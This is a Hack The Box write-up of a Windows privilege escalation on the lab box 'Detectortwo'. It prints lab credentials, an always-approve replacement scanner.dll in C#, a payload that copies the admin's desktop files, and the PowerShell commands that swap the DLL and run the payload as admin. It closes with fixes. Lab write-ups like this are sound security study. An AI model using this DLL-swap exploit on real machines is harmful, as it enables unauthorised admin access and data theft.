---
title: "Detectortwo — Hack The Box Writeup"
description: "Windows local privilege escalation on Detectortwo by overwriting a user-writable homemade EDR DLL so an attacker binary is approved and run as admin."
category: "HTB Writeup"
tags: [hackthebox, windows, privilege-escalation, dll-hijacking, dotnet]
date: 2026-10-11
published: true
status: archive
---

**Box:** Detectortwo (HackTheBox, Windows)
**Target IP:** `10.129.12.127`
**Result:** Local privilege escalation from a normal user (`mario`) to **admin** — root flag captured.

| Flag | Value | Where it lived |
|------|-------|----------------|
| Root | `[REDACTED]` | `C:\Users\admin\Desktop\flag.txt` |

---

## 0. Words you'll need (plain-English glossary)

- **RDP (Remote Desktop):** Windows' "see the screen from far away" protocol. We log in as `mario` and get his desktop.
- **Privilege escalation ("privesc"):** Starting as a weak user and tricking the machine into giving you admin powers.
- **DLL:** A library of code that a program loads at runtime. If a program loads a DLL from a folder *you* can write to, you can swap in your own code.
- **.NET assembly:** A compiled program/library for Windows' .NET runtime. A `.exe` or `.dll` here is a .NET assembly; you can decompile it back to readable instructions.
- **EDR:** "Endpoint Detection & Response" — security software that scans files before they run. This box has a *homemade* one, and that's the flaw.
- **flag:** A short text file that proves you got in. Submitting it scores points.

Think of it like a nightclub: `detector.exe` is the bouncer, `scanner.dll` is the bouncer's clipboard of "banned people." We got to rewrite the clipboard so it says *everyone's* fine — then walked our own program straight past as a VIP (admin).

---

## 1. The setup — logging in as mario

We already had a normal domain user's credentials:

```
mario : BeatThatLazyEDR2233!
```

Because this was a headless (no monitor) attacker box, we drove RDP through a virtual screen:

```bash
# virtual display + window manager
Xvfb :99 -screen 0 1440x900x24 &
DISPLAY=:99 openbox &

# connect, and share a local folder as a drive so we can move files both ways
DISPLAY=:99 xfreerdp3 /v:10.129.12.127 /u:mario /p:'BeatThatLazyEDR2233!' \
  /cert:ignore /drive:sh,/home/arch/Desktop/AD/detectortwo/rdpshare +clipboard
```

The `/drive:sh,...` part is the key trick: it mounts our local `rdpshare/` folder inside Windows as `\\tsclient\sh`. Anything we drop there locally appears on the target, and vice-versa.

> **Tip:** we also ran a tiny PowerShell loop (`shell.ps1`) on the target that reads a `cmd.txt` from the shared folder, runs it, and writes the result back to `out.txt`. That gave us a reliable file-based "shell" without fighting the GUI for every command.

---

## 2. Finding the weakness — a writable security folder

Poking around, we found an unusual directory:

```
C:\EDR\
   detector.exe     <- the "bouncer" that scans a file then runs it as admin
   scanner.dll      <- the scanning logic
   RunAsAdmin.exe   <- what actually launches an approved file with admin rights
C:\Users\mario\Desktop\wrapper.exe   <- the thing a normal user is meant to call
```

Two facts made this exploitable:

1. **`C:\EDR\` was writable by `mario`.** A normal user could overwrite the security files.
2. **`detector.exe` runs approved files as admin.** So if we can get *our* program "approved," it runs with admin rights.

---

## 3. Reading the bouncer's rules — decompiling

The files are .NET assemblies, so we decompiled them (using `monodis`/`ikdasm`) to read what they actually do.

The important finding: `detector.exe` loads `scanner.dll` and calls a method:

```
int scanner.Scanner.scanFile(string path)
```

- If `scanFile` returns **0** → "clean" → it hands the file to `RunAsAdmin.exe` and runs it **as admin**.
- Anything else → "blocked."

So the whole decision of "is this file safe to run as admin?" lives inside `scanner.dll` — a file we're allowed to overwrite. 

---

## 4. The attack — rewrite the clipboard, run our own code

**4a. A fake scanner that approves everything.** We wrote a replacement `scanner.dll` whose `scanFile` just returns 0 — always "clean":

```csharp
namespace scanner {
    public class Scanner {
        public int scanFile(string filePath) { return 0; }
    }
}
```

It has to match the original's assembly name (`scanner`), class (`Scanner`), and method so `detector.exe` loads it without complaint.

**4b. Our payload — read the admin's flag.** We wrote a small program that reads the admin desktop and dumps anything it finds to a world-readable spot:

```csharp
// payload.cs (shortened)
string outp = @"C:\Users\Public\loot.txt";
foreach (string d in new[]{ @"C:\Users\admin\Desktop", @"C:\Users\admin" }) {
    foreach (string f in Directory.GetFiles(d)) {
        if (f.EndsWith(".txt"))
            File.AppendAllText(outp, f + " >> " + File.ReadAllText(f) + "\n");
    }
}
```

**4c. Compile both on the target** (Windows ships a C# compiler):

```powershell
$csc = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe"
& $csc /nologo /target:library /out:C:\Users\mario\scanner.dll C:\Users\mario\evilscanner.cs
& $csc /nologo /out:C:\Users\mario\payload.exe C:\Users\mario\payload.cs
```

**4d. Swap the DLL and trigger it:**

```powershell
Copy-Item C:\EDR\scanner.dll C:\Users\mario\scanner.dll.bak -Force   # back up the real one
Copy-Item C:\Users\mario\scanner.dll C:\EDR\scanner.dll -Force       # drop ours in
& C:\Users\mario\Desktop\wrapper.exe C:\Users\mario\payload.exe      # bouncer approves it, runs as admin
```

Output:

```
Starting to check the file, this can take a minute...
EDR checks passed.
Running the file as Admin.
```

The fake scanner said "clean," so `detector.exe` ran our payload with admin rights.

---

## 5. The flag

Our payload (running as admin) read the admin desktop and wrote it where we can see it:

```powershell
Get-Content C:\Users\Public\loot.txt
```

```
whoami: DETECTORTWO\admin
==== C:\Users\admin\Desktop ====
FILE: C:\Users\admin\Desktop\flag.txt
  >> [REDACTED]
```

**Root flag:** `[REDACTED]`

---

## 6. Why this worked (and how to fix it)

- **Root cause:** a security program trusted a DLL that *unprivileged users could overwrite*. The code that decides "is this safe?" must live somewhere a low-privilege user can't touch.
- **Fixes:**
  - Lock down `C:\EDR\` so only SYSTEM/Administrators can write to it.
  - Strong-name / signature-check `scanner.dll` and have `detector.exe` verify the signature before loading it.
  - Don't let a user-supplied file inherit admin rights just because a scan "passed."

> **Lesson:** a lock is only as strong as who can replace the lock. If the attacker can rewrite the rules, the rules don't protect anything.

---

## Cleanup note

`C:\EDR\scanner.dll` is currently the malicious stub; the original is backed up at `C:\Users\mario\scanner.dll.bak`. Restore it with:

```powershell
Copy-Item C:\Users\mario\scanner.dll.bak C:\EDR\scanner.dll -Force
```
